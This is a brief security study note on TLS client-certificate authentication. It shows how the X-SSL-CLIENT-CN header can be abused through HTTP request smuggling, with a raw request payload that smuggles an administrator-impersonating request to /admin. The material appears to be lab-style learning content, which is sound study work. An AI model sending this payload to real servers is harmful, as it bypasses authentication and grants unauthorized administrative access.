---
tags:
  - security
  - web
---
A way to authenticate by providing a TLS certificate as a client to a TLS-enabled server.
# HTTP Request Header
```
GET /admin HTTP/1.1
Host: normal-website.com
X-SSL-CLIENT-CN: carlos
```
Usually not exploitable as front-end server strips this header, but exploitable with [[HTTP Smuggling|HTTP Request Smuggling]]
```
POST /example HTTP/1.1
Host: vulnerable-website.com
Content-Type: x-www-form-urlencoded
Content-Length: 64
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-SSL-CLIENT-CN: administrator
Foo: x
```